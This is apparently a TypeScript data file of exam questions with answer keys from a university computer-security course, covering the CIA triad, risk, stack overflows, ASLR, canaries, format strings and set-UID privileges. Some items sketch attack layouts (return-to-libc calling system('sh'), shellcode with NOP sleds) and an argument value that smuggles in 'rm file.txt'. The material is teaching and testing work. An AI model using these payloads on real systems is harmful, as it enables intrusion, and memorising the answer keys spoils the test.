import type { ExamQuestion } from '../../lib/exam-question';

export const mt1Recent: ExamQuestion[] = [
  {
    id: 'fsi-mt1-2024-11-13-q1',
    title: 'Zero-day e zero-click (1)',
    source: 'Teste 1, 13/11/2024',
    topic: 'conceitos',
    prompt:
      'A zero-day attack is devastating because it:\n\n- **A.** Explores an unknown vulnerability.\n- **B.** Explores a recently published but not yet fixed vulnerability.\n- **C.** Does not require any user intervention, also known as zero-click.\n- **D.** Explores calendar issues during leap years.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A chave aceita A e B: uma falha desconhecida ou sem correção pode permitir um ataque zero-day. Zero-click é ausência de interação, uma propriedade diferente.',
    reasoning:
      'A chave aceita A e B: uma falha desconhecida ou sem correção pode permitir um ataque zero-day. Zero-click é ausência de interação, uma propriedade diferente.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'self',
      checklist: [
        'A chave aceita A e B: uma falha desconhecida ou sem correção pode permitir um ataque zero-day. Zero-click é ausência de interação, uma propriedade diferente.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q2',
    title: 'Ciclo de segurança (2)',
    source: 'Teste 1, 13/11/2024',
    topic: 'conceitos',
    prompt:
      'How can we fill the following security cycle?\n\nCycle: A is materialised by attacks; attacks exploit B; B expose to C; C are mitigated by countermeasures; countermeasures protect D; D are compromised by A.',
    solution: '**B.** A=Threats; B=Vulnerabilities; C=Risks; D=Assets',
    reasoning:
      'A=Threats, B=Vulnerabilities, C=Risks e D=Assets. Ataques exploram falhas; contramedidas mitigam riscos e protegem ativos.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'A=Zero-Days; B=Threats; C=Exploits; D=Assets',
          correct: false,
          explanation:
            'Incorreta. A=Threats, B=Vulnerabilities, C=Risks e D=Assets. Ataques exploram falhas; contramedidas mitigam riscos e protegem ativos.',
        },
        {
          text: 'A=Threats; B=Vulnerabilities; C=Risks; D=Assets',
          correct: true,
          explanation:
            'Correta. A=Threats, B=Vulnerabilities, C=Risks e D=Assets. Ataques exploram falhas; contramedidas mitigam riscos e protegem ativos.',
        },
        {
          text: 'A=Perimeter; B=Risks; C=Threats; D=Policy',
          correct: false,
          explanation:
            'Incorreta. A=Threats, B=Vulnerabilities, C=Risks e D=Assets. Ataques exploram falhas; contramedidas mitigam riscos e protegem ativos.',
        },
        {
          text: 'A=Vulnerabilities; B=Assets; C=Malware; D=System',
          correct: false,
          explanation:
            'Incorreta. A=Threats, B=Vulnerabilities, C=Risks e D=Assets. Ataques exploram falhas; contramedidas mitigam riscos e protegem ativos.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q3',
    title: 'Tríade CIA (3)',
    source: 'Teste 1, 13/11/2024',
    topic: 'conceitos',
    prompt:
      'Security is made of various axes. What does the CIA triad stand for?',
    solution: '**D.** Confidentiality / Integrity / Availability',
    reasoning:
      'CIA significa Confidentiality, Integrity e Availability. Autenticação não substitui disponibilidade.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Cost / Immutability / Authentication',
          correct: false,
          explanation:
            'Incorreta. CIA significa Confidentiality, Integrity e Availability. Autenticação não substitui disponibilidade.',
        },
        {
          text: 'Countermeasure / Injection / Availability',
          correct: false,
          explanation:
            'Incorreta. CIA significa Confidentiality, Integrity e Availability. Autenticação não substitui disponibilidade.',
        },
        {
          text: 'Confidentiality / Integrity / Authentication',
          correct: false,
          explanation:
            'Incorreta. CIA significa Confidentiality, Integrity e Availability. Autenticação não substitui disponibilidade.',
        },
        {
          text: 'Confidentiality / Integrity / Availability',
          correct: true,
          explanation:
            'Correta. CIA significa Confidentiality, Integrity e Availability. Autenticação não substitui disponibilidade.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q4',
    title: 'Gestão de risco (4)',
    source: 'Teste 1, 13/11/2024',
    topic: 'conceitos',
    prompt:
      'Which term is not associated to the risk management security model?',
    solution: '**B.** Formal security proof.',
    reasoning:
      'Uma prova formal pertence ao modelo binário. Gestão de risco compara perdas, custos e mitigação.',
    explanation:
      '/cadeiras/fsi/principios-seguranca/#ativo-ameaça-e-vulnerabilidade',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Security engineering.',
          correct: false,
          explanation:
            'Incorreta. Uma prova formal pertence ao modelo binário. Gestão de risco compara perdas, custos e mitigação.',
        },
        {
          text: 'Formal security proof.',
          correct: true,
          explanation:
            'Correta. Uma prova formal pertence ao modelo binário. Gestão de risco compara perdas, custos e mitigação.',
        },
        {
          text: 'Mitigation.',
          correct: false,
          explanation:
            'Incorreta. Uma prova formal pertence ao modelo binário. Gestão de risco compara perdas, custos e mitigação.',
        },
        {
          text: 'Resilience.',
          correct: false,
          explanation:
            'Incorreta. Uma prova formal pertence ao modelo binário. Gestão de risco compara perdas, custos e mitigação.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q5',
    title: 'Spraying e ASLR (5)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt: 'A memory “spraying” attack is effective to bypass:',
    solution: '**D.** Address Layout Randomisation (ASLR).',
    reasoning:
      'Muitas cópias do payload aumentam a probabilidade de acertar numa região útil apesar da aleatorização. Spraying não torna executável uma página NX.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Userland vs Kernel memory protections.',
          correct: false,
          explanation:
            'Incorreta. Muitas cópias do payload aumentam a probabilidade de acertar numa região útil apesar da aleatorização. Spraying não torna executável uma página NX.',
        },
        {
          text: 'Just-in-Time (JIT) memory restrictions.',
          correct: false,
          explanation:
            'Incorreta. Muitas cópias do payload aumentam a probabilidade de acertar numa região útil apesar da aleatorização. Spraying não torna executável uma página NX.',
        },
        {
          text: 'Write or Execute memory protections.',
          correct: false,
          explanation:
            'Incorreta. Muitas cópias do payload aumentam a probabilidade de acertar numa região útil apesar da aleatorização. Spraying não torna executável uma página NX.',
        },
        {
          text: 'Address Layout Randomisation (ASLR).',
          correct: true,
          explanation:
            'Correta. Muitas cópias do payload aumentam a probabilidade de acertar numa região útil apesar da aleatorização. Spraying não torna executável uma página NX.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q6',
    title: 'Verificação do canário (6)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'A canary seeks to prevent stack modification. It is impossible to “smash the stack”:',
    solution:
      '**D.** If the canary’s value has changed when jumping to the return address.',
    reasoning:
      'Antes do retorno protegido, um canário alterado provoca aborto. Não impede toda a escrita na stack nem ataques que preservem o valor.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Without guessing the canary’s position.',
          correct: false,
          explanation:
            'Incorreta. Antes do retorno protegido, um canário alterado provoca aborto. Não impede toda a escrita na stack nem ataques que preservem o valor.',
        },
        {
          text: 'Without reading the canary’s value.',
          correct: false,
          explanation:
            'Incorreta. Antes do retorno protegido, um canário alterado provoca aborto. Não impede toda a escrita na stack nem ataques que preservem o valor.',
        },
        {
          text: 'If the canary’s value has changed when calling the next function.',
          correct: false,
          explanation:
            'Incorreta. Antes do retorno protegido, um canário alterado provoca aborto. Não impede toda a escrita na stack nem ataques que preservem o valor.',
        },
        {
          text: 'If the canary’s value has changed when jumping to the return address.',
          correct: true,
          explanation:
            'Correta. Antes do retorno protegido, um canário alterado provoca aborto. Não impede toda a escrita na stack nem ataques que preservem o valor.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q7',
    title: 'Return-to-libc e argumentos (7)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'Consider that we want to subvert a vulnerable program to behave like a malicious program by controlling evil. How shall we modify the stack?\n\n```c\nvoid func(char *evil) {\n  char buf[128];\n  strcpy(buf, evil);\n  // ...\n}\n// Desired behaviour: system("sh"); exit();\n```\n\nNumbered 4-byte stack slots from the figure: 0=buf start at 0x000000; 1=saved frame pointer at 0x000080; 2=return address at 0x000084; 3 at 0x000088; 4 at 0x00008C; 5 at 0x000090; 6 at 0x000094. Addresses are schematic.',
    solution: '**A.** 0 ="sh"; 2 =&system; 3 =&exit; 4 =0x000000',
    reasoning:
      'A coloca system no retorno, exit no retorno de system e o ponteiro para sh no primeiro argumento. Endereços são abstratos; um payload real depende também de bytes NUL e proteções de memória.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: '0 ="sh"; 2 =&system; 3 =&exit; 4 =0x000000',
          correct: true,
          explanation:
            'Correta. A coloca system no retorno, exit no retorno de system e o ponteiro para sh no primeiro argumento. Endereços são abstratos; um payload real depende também de bytes NUL e proteções de memória.',
        },
        {
          text: '2 =&system; 4 =&exit; 5 =0x000090; 6 ="sh"',
          correct: false,
          explanation:
            'Incorreta. A coloca system no retorno, exit no retorno de system e o ponteiro para sh no primeiro argumento. Endereços são abstratos; um payload real depende também de bytes NUL e proteções de memória.',
        },
        {
          text: '1 =&exit; 2 =&system; 3 ="sh"; 4 =0x000088;',
          correct: false,
          explanation:
            'Incorreta. A coloca system no retorno, exit no retorno de system e o ponteiro para sh no primeiro argumento. Endereços são abstratos; um payload real depende também de bytes NUL e proteções de memória.',
        },
        {
          text: '1 =&system; 2 =&exit; 3 =0x00008C; 4 ="sh"',
          correct: false,
          explanation:
            'Incorreta. A coloca system no retorno, exit no retorno de system e o ponteiro para sh no primeiro argumento. Endereços são abstratos; um payload real depende também de bytes NUL e proteções de memória.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q8',
    title: 'Overflow no OpenSSH (8)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'Consider the following OpenSSH code, where an attacker controls nresp. The vulnerability is not:\n\n```c\nif (nresp > 0) {\n  response = xmalloc(nresp * sizeof(char *));\n  for (i = 0; i < nresp; i++)\n    response[i] = packet_get_string(NULL);\n}\n```',
    solution: '**D.** A stack overflow.',
    reasoning:
      'A multiplicação pode gerar uma alocação pequena na heap, seguida de escritas fora dos limites. Não é um buffer da stack.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'An integer overflow.',
          correct: false,
          explanation:
            'Incorreta. A multiplicação pode gerar uma alocação pequena na heap, seguida de escritas fora dos limites. Não é um buffer da stack.',
        },
        {
          text: 'A heap overflow.',
          correct: false,
          explanation:
            'Incorreta. A multiplicação pode gerar uma alocação pequena na heap, seguida de escritas fora dos limites. Não é um buffer da stack.',
        },
        {
          text: 'An out-of-bounds write.',
          correct: false,
          explanation:
            'Incorreta. A multiplicação pode gerar uma alocação pequena na heap, seguida de escritas fora dos limites. Não é um buffer da stack.',
        },
        {
          text: 'A stack overflow.',
          correct: true,
          explanation:
            'Correta. A multiplicação pode gerar uma alocação pequena na heap, seguida de escritas fora dos limites. Não é um buffer da stack.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q9',
    title: 'Verificar limites de leitura (9)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'Consider the below technical explanation for the recent Crowdstrike outage. Conceptually, which could have helped to mitigate the issue? Sensors that received the new version were exposed to a latent out-of-bounds read issue in the Content Interpreter. At the next IPC notification from the operating system, the new IPC Template Instances were evaluated, specifying a comparison against the 21st input value. The Content Interpreter expected only 20 values. Therefore, the attempt to access the 21st value produced an out-of-bounds memory read beyond the end of the input data array and resulted in a system crash.',
    solution:
      '**C.** Code instrumentation when the Content Interpreter is compiled, to check the number of inputs at runtime.',
    reasoning:
      'Instrumentação que compare o índice com o número de elementos deteta a leitura do 21.º elemento num array com 20. DEP e CFI não verificam estes limites.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Data Execution Prevention, to ensure that the overflow cannot write to the 21st input.',
          correct: false,
          explanation:
            'Incorreta. Instrumentação que compare o índice com o número de elementos deteta a leitura do 21.º elemento num array com 20. DEP e CFI não verificam estes limites.',
        },
        {
          text: 'Control-Flow Integrity, to ensure that the Content Interpreter cannot read the 21st input.',
          correct: false,
          explanation:
            'Incorreta. Instrumentação que compare o índice com o número de elementos deteta a leitura do 21.º elemento num array com 20. DEP e CFI não verificam estes limites.',
        },
        {
          text: 'Code instrumentation when the Content Interpreter is compiled, to check the number of inputs at runtime.',
          correct: true,
          explanation:
            'Correta. Instrumentação que compare o índice com o número de elementos deteta a leitura do 21.º elemento num array com 20. DEP e CFI não verificam estes limites.',
        },
        {
          text: 'ARM Memory Tagging, to enforce that the overflow causes an exception.',
          correct: false,
          explanation:
            'Incorreta. Instrumentação que compare o índice com o número de elementos deteta a leitura do 21.º elemento num array com 20. DEP e CFI não verificam estes limites.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q10',
    title: 'Comportamento inseguro em C (10)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'In the semantics of the C language, unsafe behavior includes:\n\n- **A.** Accessing an invalid memory region.\n- **B.** Optimization that eliminates dead code.\n- **C.** All the options are true.\n- **D.** Overflows in bounded integer arithmetic.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A é inequívoca. D depende do tipo: overflow signed é indefinido, mas unsigned tem wrap-around definido. A chave marca A; a formulação não permite rejeitar D sem fixar o tipo. Eliminar código morto não é, por si, um erro.',
    reasoning:
      'A é inequívoca. D depende do tipo: overflow signed é indefinido, mas unsigned tem wrap-around definido. A chave marca A; a formulação não permite rejeitar D sem fixar o tipo. Eliminar código morto não é, por si, um erro.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'self',
      checklist: [
        'A é inequívoca. D depende do tipo: overflow signed é indefinido, mas unsigned tem wrap-around definido. A chave marca A; a formulação não permite rejeitar D sem fixar o tipo. Eliminar código morto não é, por si, um erro.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q11',
    title: 'Offset numa format string (11)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'The Format-String Vulnerability Lab had the following code. (The stack grows from higher to lower memory addresses.) Why was it important to know how many %x format specifiers were needed to print the first 4 bytes of the user-provided stdin input? \n\n```c\nchar buf[1500];\nint length = fread(buf, sizeof(char), 1500, stdin);\nprintf(buf);\n```',
    solution: '**D.** To read from any user-provided address.',
    reasoning:
      'Localizar o buffer entre os argumentos aparentes permite colocar aí um endereço e desreferenciá-lo com %s. O tamanho lido por fread não limita a memória lida por printf.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'To overwrite the return address.',
          correct: false,
          explanation:
            'Incorreta. Localizar o buffer entre os argumentos aparentes permite colocar aí um endereço e desreferenciá-lo com %s. O tamanho lido por fread não limita a memória lida por printf.',
        },
        {
          text: 'To write to any higher stack address.',
          correct: false,
          explanation:
            'Incorreta. Localizar o buffer entre os argumentos aparentes permite colocar aí um endereço e desreferenciá-lo com %s. O tamanho lido por fread não limita a memória lida por printf.',
        },
        {
          text: 'To read from any lower stack address.',
          correct: false,
          explanation:
            'Incorreta. Localizar o buffer entre os argumentos aparentes permite colocar aí um endereço e desreferenciá-lo com %s. O tamanho lido por fread não limita a memória lida por printf.',
        },
        {
          text: 'To read from any user-provided address.',
          correct: true,
          explanation:
            'Correta. Localizar o buffer entre os argumentos aparentes permite colocar aí um endereço e desreferenciá-lo com %s. O tamanho lido por fread não limita a memória lida por printf.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q12',
    title: 'Disposição do payload (12)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'Remember the code from the Buffer Overflow Attack Lab. Assume that strlen(str)=516 and that the shellcode has 20 bytes. Consider an architecture where addresses are aligned with multiples of 4 bytes. Which of the following input strings would yield a successful attack? \n\n```c\nint bof(char *str) {\n  char buffer[100];\n  strcpy(buffer, str);\n  return 1;\n}\n```\n\n- **A.** Place the shellcode at all 20-byte positions from 20 to 80, write 0x90 to all 4-byte positions from 0 to 16, and write &buffer to all 4-byte positions from 100 to 512.\n- **B.** Place the shellcode at str[400] and write &buffer+400 to all 4-byte positions from 100 to 396.\n- **C.** All the options are correct.\n- **D.** Place the shellcode at str[496], write 0x90 to all 4-byte positions from 0 to 100, and write &buffer+496 to all 4-byte positions from 100 to 492.\n\nCompare the alternatives and justify your answer.',
    solution:
      'A chave C pressupõe o layout e proteções desativadas do laboratório: A salta para um NOP sled, B e D para shellcode. O enunciado não fixa a posição do retorno; sem garantir que está no intervalo sobrescrito, nem todas têm sucesso garantido.',
    reasoning:
      'A chave C pressupõe o layout e proteções desativadas do laboratório: A salta para um NOP sled, B e D para shellcode. O enunciado não fixa a posição do retorno; sem garantir que está no intervalo sobrescrito, nem todas têm sucesso garantido.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'self',
      checklist: [
        'A chave C pressupõe o layout e proteções desativadas do laboratório: A salta para um NOP sled, B e D para shellcode. O enunciado não fixa a posição do retorno; sem garantir que está no intervalo sobrescrito, nem todas têm sucesso garantido.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q13',
    title: 'Off-by-one no frame (13)',
    source: 'Teste 1, 13/11/2024',
    topic: 'software',
    prompt:
      'A stack buffer overflow of 1 byte, known as off-by-1, will never directly allow to change:\n\n- **A.** A stack canary.\n- **B.** A local variable.\n- **C.** A return address.\n- **D.** A frame pointer.\n\nCompare the alternatives and justify your answer.',
    solution:
      'No layout do laboratório, um byte após o buffer pode alcançar uma variável, canário ou frame pointer, mas não o retorno além desses campos. A chave C depende desse layout; não é regra universal.',
    reasoning:
      'No layout do laboratório, um byte após o buffer pode alcançar uma variável, canário ou frame pointer, mas não o retorno além desses campos. A chave C depende desse layout; não é regra universal.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'self',
      checklist: [
        'No layout do laboratório, um byte após o buffer pode alcançar uma variável, canário ou frame pointer, mas não o retorno além desses campos. A chave C depende desse layout; não é regra universal.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q14',
    title: 'Ataques ao hipervisor (14)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'An hypervisor allows to run virtual machines (VMs) over a host OS/hardware. Which is true?',
    solution:
      '**D.** It may be vulnerable to attacks that are undetectable to VMs.',
    reasoning:
      'Um hipervisor comprometido pode manipular VMs sem que estas observem o seu estado. Virtualização não garante indistinguibilidade nem limita ataques a side channels.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'It makes it difficult for an OS to know that it is running inside a VM.',
          correct: false,
          explanation:
            'Incorreta. Um hipervisor comprometido pode manipular VMs sem que estas observem o seu estado. Virtualização não garante indistinguibilidade nem limita ataques a side channels.',
        },
        {
          text: 'It guarantees that a VM has the same behavior as the non-virtualized OS.',
          correct: false,
          explanation:
            'Incorreta. Um hipervisor comprometido pode manipular VMs sem que estas observem o seu estado. Virtualização não garante indistinguibilidade nem limita ataques a side channels.',
        },
        {
          text: 'It ensures that an attacker can only break isolation between VMs via side-channels.',
          correct: false,
          explanation:
            'Incorreta. Um hipervisor comprometido pode manipular VMs sem que estas observem o seu estado. Virtualização não garante indistinguibilidade nem limita ataques a side channels.',
        },
        {
          text: 'It may be vulnerable to attacks that are undetectable to VMs.',
          correct: true,
          explanation:
            'Correta. Um hipervisor comprometido pode manipular VMs sem que estas observem o seu estado. Virtualização não garante indistinguibilidade nem limita ataques a side channels.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q15',
    title: 'Arranque verificado (15)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'How can an attacker bypass OS protections and compromise the OS boot even when the various boot components are digitally signed and validated before load to form a Root-of-Trust?',
    solution: '**B.** Exploring hardware-level side-channels.',
    reasoning:
      'Assinaturas não eliminam canais laterais do hardware. Alterar um bootloader sem assinatura válida deve ser detetado pela cadeia de verificação.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Disabling network access to prevent updates.',
          correct: false,
          explanation:
            'Incorreta. Assinaturas não eliminam canais laterais do hardware. Alterar um bootloader sem assinatura válida deve ser detetado pela cadeia de verificação.',
        },
        {
          text: 'Exploring hardware-level side-channels.',
          correct: true,
          explanation:
            'Correta. Assinaturas não eliminam canais laterais do hardware. Alterar um bootloader sem assinatura válida deve ser detetado pela cadeia de verificação.',
        },
        {
          text: 'All of the other options.',
          correct: false,
          explanation:
            'Incorreta. Assinaturas não eliminam canais laterais do hardware. Alterar um bootloader sem assinatura válida deve ser detetado pela cadeia de verificação.',
        },
        {
          text: 'Changing the bootloader.',
          correct: false,
          explanation:
            'Incorreta. Assinaturas não eliminam canais laterais do hardware. Alterar um bootloader sem assinatura válida deve ser detetado pela cadeia de verificação.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q16',
    title: 'Matriz de acessos (16)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt: 'Which is an advantage of using an Access Control Matrix?',
    solution:
      '**A.** It allows full configuration of the permissions of actors on resources.',
    reasoning:
      'A matriz representa os direitos de cada ator sobre cada recurso. ACL organiza por recurso, capabilities por ator, e RBAC por papel.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'It allows full configuration of the permissions of actors on resources.',
          correct: true,
          explanation:
            'Correta. A matriz representa os direitos de cada ator sobre cada recurso. ACL organiza por recurso, capabilities por ator, e RBAC por papel.',
        },
        {
          text: 'It allows local storage next to each resource.',
          correct: false,
          explanation:
            'Incorreta. A matriz representa os direitos de cada ator sobre cada recurso. ACL organiza por recurso, capabilities por ator, e RBAC por papel.',
        },
        {
          text: 'It allows local storage next to each actor.',
          correct: false,
          explanation:
            'Incorreta. A matriz representa os direitos de cada ator sobre cada recurso. ACL organiza por recurso, capabilities por ator, e RBAC por papel.',
        },
        {
          text: 'It allows aggregating actor and resources using roles.',
          correct: false,
          explanation:
            'Incorreta. A matriz representa os direitos de cada ator sobre cada recurso. ACL organiza por recurso, capabilities por ator, e RBAC por papel.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q17',
    title: 'Memória do kernel (17)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'An OS virtual memory mechanism is susceptible to security concerns, not including:',
    solution:
      '**D.** A non-root user may have permissions to read kernel memory.',
    reasoning:
      'Um processo não privilegiado não recebe permissão direta para ler memória protegida do kernel. Mapeamento não implica permissão; falhas microarquiteturais podem romper a proteção.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Different user processes are mapped to the same kernel memory.',
          correct: false,
          explanation:
            'Incorreta. Um processo não privilegiado não recebe permissão direta para ler memória protegida do kernel. Mapeamento não implica permissão; falhas microarquiteturais podem romper a proteção.',
        },
        {
          text: 'A non-root user process may have permissions to read memory of other processes.',
          correct: false,
          explanation:
            'Incorreta. Um processo não privilegiado não recebe permissão direta para ler memória protegida do kernel. Mapeamento não implica permissão; falhas microarquiteturais podem romper a proteção.',
        },
        {
          text: 'Cache of page tables may be subject to sidechannel attacks.',
          correct: false,
          explanation:
            'Incorreta. Um processo não privilegiado não recebe permissão direta para ler memória protegida do kernel. Mapeamento não implica permissão; falhas microarquiteturais podem romper a proteção.',
        },
        {
          text: 'A non-root user may have permissions to read kernel memory.',
          correct: true,
          explanation:
            'Correta. Um processo não privilegiado não recebe permissão direta para ler memória protegida do kernel. Mapeamento não implica permissão; falhas microarquiteturais podem romper a proteção.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q18',
    title: 'EUID temporário (18)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'Process privileges may be adjusted at runtime by system calls that manipulate the Effective User ID (EUID), Saved User ID (SUID) and Real User ID (RUID). Which is true?',
    solution:
      '**D.** seteuid temporarily changes privileges, by modifying EUID but not RUID and SUID.',
    reasoning:
      'seteuid altera EUID preservando RUID e SUID. Um setuid privilegiado pode mudar os três, retirando a recuperação simples de root.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'seteuid permanently changes privileges, by modifying EUID, RUID and SUID.',
          correct: false,
          explanation:
            'Incorreta. seteuid altera EUID preservando RUID e SUID. Um setuid privilegiado pode mudar os três, retirando a recuperação simples de root.',
        },
        {
          text: 'setuid temporarily changes privileges, by modifying EUID and SUID, but not RUID.',
          correct: false,
          explanation:
            'Incorreta. seteuid altera EUID preservando RUID e SUID. Um setuid privilegiado pode mudar os três, retirando a recuperação simples de root.',
        },
        {
          text: 'setuid permanently changes privileges, by modifying EUID and RUID but not SUID.',
          correct: false,
          explanation:
            'Incorreta. seteuid altera EUID preservando RUID e SUID. Um setuid privilegiado pode mudar os três, retirando a recuperação simples de root.',
        },
        {
          text: 'seteuid temporarily changes privileges, by modifying EUID but not RUID and SUID.',
          correct: true,
          explanation:
            'Correta. seteuid altera EUID preservando RUID e SUID. Um setuid privilegiado pode mudar os três, retirando a recuperação simples de root.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q19',
    title: 'Níveis de privilégio (19)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'What are the hardware privilege levels offered by a modern processor used for?',
    solution:
      '**A.** They allow separating kernel operation from user applications.',
    reasoning:
      'O hardware separa operações do kernel das aplicações. A política de ficheiros é implementada pelo sistema operativo.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'They allow separating kernel operation from user applications.',
          correct: true,
          explanation:
            'Correta. O hardware separa operações do kernel das aplicações. A política de ficheiros é implementada pelo sistema operativo.',
        },
        {
          text: 'They allow detecting when the OS misbehaves.',
          correct: false,
          explanation:
            'Incorreta. O hardware separa operações do kernel das aplicações. A política de ficheiros é implementada pelo sistema operativo.',
        },
        {
          text: 'They restrict inter-process communication to system calls.',
          correct: false,
          explanation:
            'Incorreta. O hardware separa operações do kernel das aplicações. A política de ficheiros é implementada pelo sistema operativo.',
        },
        {
          text: 'They enforce filesystem access control policies.',
          correct: false,
          explanation:
            'Incorreta. O hardware separa operações do kernel das aplicações. A política de ficheiros é implementada pelo sistema operativo.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q20',
    title: 'Interpretação pela shell (20)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'Remember the Environment Variable and Set-UID Program Lab. Consider that an attacker defines a variable char arg[20] = "file.txt ; rm file.txt\\0". Which C code will remove the file.txt file?',
    solution:
      '**A.** sprintf(command, "%s %s", "/bin/cat", arg); system(command);',
    reasoning:
      'A entrega à shell `/bin/cat file.txt ; rm file.txt`, que executa dois comandos. Aspas em C conservam um argumento. execve é pseudocódigo na prova: argv real é um vetor terminado por NULL; arg também precisa de espaço suficiente.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'sprintf(command, "%s %s", "/bin/cat", arg); system(command);',
          correct: true,
          explanation:
            'Correta. A entrega à shell `/bin/cat file.txt ; rm file.txt`, que executa dois comandos. Aspas em C conservam um argumento. execve é pseudocódigo na prova: argv real é um vetor terminado por NULL; arg também precisa de espaço suficiente.',
        },
        {
          text: 'execve("/bin/cat",arg,environ); where environ contains all current environment variables.',
          correct: false,
          explanation:
            'Incorreta. A entrega à shell `/bin/cat file.txt ; rm file.txt`, que executa dois comandos. Aspas em C conservam um argumento. execve é pseudocódigo na prova: argv real é um vetor terminado por NULL; arg também precisa de espaço suficiente.',
        },
        {
          text: 'sprintf(command, "%s \\"%s\\"", "/bin/cat", arg); system(command);',
          correct: false,
          explanation:
            'Incorreta. A entrega à shell `/bin/cat file.txt ; rm file.txt`, que executa dois comandos. Aspas em C conservam um argumento. execve é pseudocódigo na prova: argv real é um vetor terminado por NULL; arg também precisa de espaço suficiente.',
        },
        {
          text: 'execve("/bin/cat",arg,NULL);',
          correct: false,
          explanation:
            'Incorreta. A entrega à shell `/bin/cat file.txt ; rm file.txt`, que executa dois comandos. Aspas em C conservam um argumento. execve é pseudocódigo na prova: argv real é um vetor terminado por NULL; arg também precisa de espaço suficiente.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2024-11-13-q21',
    title: 'Mecanismos comuns (21)',
    source: 'Teste 1, 13/11/2024',
    topic: 'sistemas',
    prompt:
      'Ensuring different access control mechanisms for users with different privilege levels is an example of which system’s fundamental security principle?',
    solution: '**D.** Least common mechanism.',
    reasoning:
      'Least common mechanism reduz mecanismos partilhados entre níveis de privilégio. Least privilege limita direitos, mas não exige mecanismos diferentes.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
